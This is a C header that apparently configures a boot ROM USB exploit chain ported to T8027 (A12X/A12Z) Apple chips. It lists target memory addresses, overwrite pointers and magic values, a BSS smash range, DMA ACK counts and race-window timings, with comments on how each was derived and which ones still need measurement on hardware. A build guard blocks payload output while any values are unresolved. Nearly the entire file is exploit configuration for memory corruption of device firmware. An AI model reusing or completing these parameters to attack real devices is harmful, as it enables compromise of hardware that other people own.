/*
 * T8027 (A12X / A12Z) — heap configuration, closed static values, and the
 * measurements that still have to happen on hardware.
 *
 * docs/t8027-heap-layout.md changed the shape of this file.  The allocator
 * is the same code as T8030's, at the same heap base and size
 * (heap_init(0x19C028000, 0x8000)); the BSS objects the chain needs are not
 * one uniform delta from T8030, but they are mapped by object group; and D1
 * is not an independent unknown: it is the DMA cursor position produced by
 * the DART/panic-object position and the exploit's fixed ACK counts.
 *
 * This file therefore no longer treats every value as one undifferentiated
 * bag of T8030 numbers.  Values with a T8027 instruction/object provenance
 * are closed here and have no placeholder marker.  The remaining markers are
 * split deliberately:
 *
 *   T8027_PH_RUNTIME_*  runtime-only measurements or hardware calibration
 *   T8027_PH_STATIC_*   static-analysis questions the heap document did not
 *                       close (these are not runtime measurements)
 *
 * The payload guards still use T8027_PLACEHOLDER_COUNT.  A guessed SRAM
 * address is not a payload, so nothing is installed into resources/ while
 * either class is nonzero.
 */

#pragma once

/* ------------------------------------------------------------------ */
/* Closed static values                                               */
/*                                                                    */
/* These are the values the heap reconstruction either read out of the */
/* T8027 image directly or mapped by instruction-level object          */
/* correspondence.  They are not placeholders.                         */
/* ------------------------------------------------------------------ */

/* D4 — the allocation/object length written into the panic-object     */
/* repair.  This is a protocol/object value, unchanged from T8030.     */
#define T8027_PANIC_OBJ_LEN       0x4e00

/* D7 — the two BSS pointers whose T8027 objects are confirmed.  The   */
/* overwrite stores only their low 32 bits (the SRAM high bits are      */
/* implicit in this buffer), so these macros intentionally have the    */
/* same 0x9C...... shape as upstream's T8030 values.                   */
/*                                                                     */
/* ADDR_B: 0x19C00C460, the task-list head.  Confirmed by the .data    */
/* self-pair and by task_init's insertion site.                        */
#define T8027_LOCKREF_ADDR_B      0x9C00C460
/* ADDR_C: 0x19C010618, idle-task + 8.  The idle task moved from       */
/* 0x19C0107C0 on T8030 to 0x19C010610 on T8027 (-0x1B0).  M4 re-audit */
/* closed the ambiguity: T8030 0x19C0107C8 is idle-task+8 in the task   */
/* creation/list-insertion paths, while the coincidental T8027          */
/* 0x19C0107C8 is the scheduler critical-depth counter.  Use the task   */
/* member here, not the scheduler field.                               */
#define T8027_LOCKREF_ADDR_C      0x9C010618
/* The four magic words are overwrite markers/values, not addresses.   */
#define T8027_LOCKREF_MAGIC_A     0x68
#define T8027_LOCKREF_MAGIC_B     0x69
#define T8027_LOCKREF_MAGIC_C     0x71
#define T8027_LOCKREF_MAGIC_D     0x72

/* D9 — the backward BSS smash.  The same base/length pair remains      */
/* valid on T8027: [base - 0x5030, base] covers both confirmed targets  */
/* below and keeps T8030's distance from the BSS end.                   */
#define T8027_BSS_SMASH_BASE      0x19C014FBC
#define T8027_BSS_SMASH_DWORDS    0x140C

/* D10 — the T8027 USB driver block base is confirmed at -0x1F0 from    */
/* T8030: 0x19C010A54 -> 0x19C010864.  MAGIC_0 is the driver's constant */
/* one and MAGIC_3 is the EP0 status word compared in the ROM.  The    */
/* middle two values remain runtime USB-state candidates below.        */
#define T8027_USB_MAGIC_BASE      0x19C010864
#define T8027_USB_MAGIC_0         1
#define T8027_USB_MAGIC_3         0x300A

/* D11 — the x22 validation struct base is confirmed at -0x1B0 from     */
/* T8030: 0x19C010208 -> 0x19C010058.  Its contents are unchanged and   */
/* already confirmed: [+0x10] = 0x100008FB4 and [+0x4C] = 1.            */
#define T8027_X22_STRUCT_BASE     0x19C010058

/* ------------------------------------------------------------------ */
/* Runtime measurement 1: heap geometry                               */
/*                                                                    */
/* One heap measurement closes this whole group.  The cursor law is     */
/* exact: the DMA cursor moves -4 bytes per ACK.  With the shipped ACK  */
/* counts, D1 = D3_object_low - 0x10C38 and the panic-object transfer   */
/* cursor is D3_object_low + 0xCC.  The T8030-compatible candidate is   */
/* D3_object_low = 0x19C029440, hence SHC_START = 0x19C018808.          */
/*                                                                    */
/* The candidate is still a hypothesis because driver-descriptor-driven */
/* allocations can move the heap image.  Measure the object/cursor once */
/* (the heap document's 0x33-ACK canary), then update                   */
/* T8027_PANIC_OBJ_LOW and the heap-object ADDR_A candidate.  The ACK   */
/* counts are part of the same geometry: their total drift must remain  */
/* consistent with the SHC_START relation.  For a target that is an      */
/* idle-task field, the -0x1B0 task movement is a 0x6C-ACK displacement; */
/* the heap report states the corresponding count shift, and any use of  */
/* it has to preserve the total drift or re-derive SHC_START.            */
/* ------------------------------------------------------------------ */
#define T8027_PH_RUNTIME_HEAP_GEOMETRY 1

#define T8027_PANIC_OBJ_LOW       0x19C029440
#define T8027_SHC_START           (T8027_PANIC_OBJ_LOW - 0x10C38)
#define T8027_PANICDEPTH_OW_START (T8027_PANIC_OBJ_LOW + 0xCC)
#define T8027_PANIC_OBJ_A         (T8027_PANIC_OBJ_LOW + 0x98)
#define T8027_PANIC_OBJ_B         (T8027_PANIC_OBJ_LOW + 0xA0)

/* Low 32 bits of the heap object used by the lockref smash.  This was  */
/* not found statically; it stays tied to the same heap measurement.    */
#define T8027_LOCKREF_ADDR_A      0x9C028858

/* Candidate ACK counts.  The -4 bytes/ACK law is confirmed; the exact  */
/* task-facing counts still have to be validated against the measured   */
/* heap layout.  Counts 1+2+lockref(0x81)+3 currently reproduce the     */
/* confirmed 0x10D04-byte displacement for candidate object low above.  */
#define T8027_PUSH_COUNT_1        (0x300 + 3)
#define T8027_PUSH_COUNT_2        (0x18 + 6 - 3)
#define T8027_PUSH_COUNT_3        (3 * 0x1536)
#define T8027_PUSH_COUNT_4        (3 * 0x405)

/* ------------------------------------------------------------------ */
/* Runtime measurement 2: main task saved-x30 slot                      */
/*                                                                    */
/* SP_EL0 is 0x19C01E000 in T8020, T8027 and T8030, but the -0xF8 frame */
/* offset is still the unproven T8030 link.  This is needed only by the */
/* CUSTOM_BOOT handler path, not by the restart payload itself.         */
/* ------------------------------------------------------------------ */
#define T8027_PH_RUNTIME_MAIN_TASK_STACK_LR 1
#define T8027_MAIN_TASK_STACK_LR    0x19C01DF08

/* ------------------------------------------------------------------ */
/* Runtime measurement 3: USB driver state                              */
/*                                                                    */
/* These two words are computed by the driver from the USB controller's */
/* runtime configuration register:                                      */
/*   MAGIC_1 = (1 << (mps_log2 + 4)) - 1                                */
/*   MAGIC_2 = (0x800 << burst_log2) - 1                                */
/* The formulas are identical in T8027 and T8030 and the T8030 values   */
/* are the first candidates, but the input bitfields are hardware state */
/* rather than ROM immediates.  Do not mistake these for closed static  */
/* constants.                                                           */
/* ------------------------------------------------------------------ */
#define T8027_PH_RUNTIME_USB_STATE 1
#define T8027_USB_MAGIC_1         0x3FF
#define T8027_USB_MAGIC_2         0x7FFFF

/* ------------------------------------------------------------------ */
/* Runtime measurement 4: device scheduling window                      */
/*                                                                    */
/* 133 us is the T8030 scheduling-window number.  Nothing in either     */
/* image derives the T8027 value.                                       */
/* ------------------------------------------------------------------ */
#define T8027_PH_RUNTIME_RACE_WINDOW 1
#define T8027_PUSH_SLEEP_US       (133)

/* ------------------------------------------------------------------ */
/* Runtime measurement 5: host/device timing calibration                */
/*                                                                    */
/* The crazy-transfer delay and the post-fcall delay are timing values. */
/* They are hardware calibration, not ROM data.  The shared             */
/* reset_dma_buf() 2 us sleep is deliberately not rewired here; the M3  */
/* report records it with this timing group so it is not forgotten.     */
/* ------------------------------------------------------------------ */
#define T8027_PH_RUNTIME_TIMING   1
#define T8027_CRAZY_DELAY_US      (2)
#define T8027_FCALL_DELAY_MS      (286)

/* ------------------------------------------------------------------ */
/* Static-analysis remainder: D4's pointer value                        */
/*                                                                    */
/* This is not runtime heap state.  0x19C01031D was a T8030 BSS pointer */
/* and must not be carried over.  M4 strengthened the candidate: the    */
/* nearby T8030 object at 0x19C010320 corresponds instruction-for-       */
/* instruction to T8027 0x19C010170, and the panic counter likewise     */
/* maps 0x19C010350 -> 0x19C0101A0.  Thus 0x19C01016D preserves both    */
/* the -0x1B0 object mapping and the exploit-chosen -3 displacement.    */
/* The odd low-bit encoding still has no proven semantics, so this is   */
/* a reverse-engineering remainder rather than a closed value.          */
/* ------------------------------------------------------------------ */
#define T8027_PH_STATIC_PANIC_OBJ_PTR 1
#define T8027_PANIC_OBJ_PTR       0x19C01016D

/* ------------------------------------------------------------------ */
/* Counts and guards.                                                   */
/* ------------------------------------------------------------------ */

#define T8027_RUNTIME_PLACEHOLDER_COUNT ( \
      T8027_PH_RUNTIME_HEAP_GEOMETRY \
    + T8027_PH_RUNTIME_MAIN_TASK_STACK_LR \
    + T8027_PH_RUNTIME_USB_STATE \
    + T8027_PH_RUNTIME_RACE_WINDOW \
    + T8027_PH_RUNTIME_TIMING \
)

#define T8027_STATIC_PLACEHOLDER_COUNT ( \
      T8027_PH_STATIC_PANIC_OBJ_PTR \
)

#define T8027_PLACEHOLDER_COUNT ( \
      T8027_RUNTIME_PLACEHOLDER_COUNT \
    + T8027_STATIC_PLACEHOLDER_COUNT \
)

#if (T8027_PLACEHOLDER_COUNT > 0) && defined(T8027_BUILD_PAYLOAD) && !defined(T8027_ALLOW_PLACEHOLDERS)
#error "T8027 payload build with unresolved placeholders: see usb_req_handler/targets/t8027/placeholders.h (runtime and static-analysis counts are separated there). Refusing to emit a payload that embeds guessed SRAM addresses."
#endif
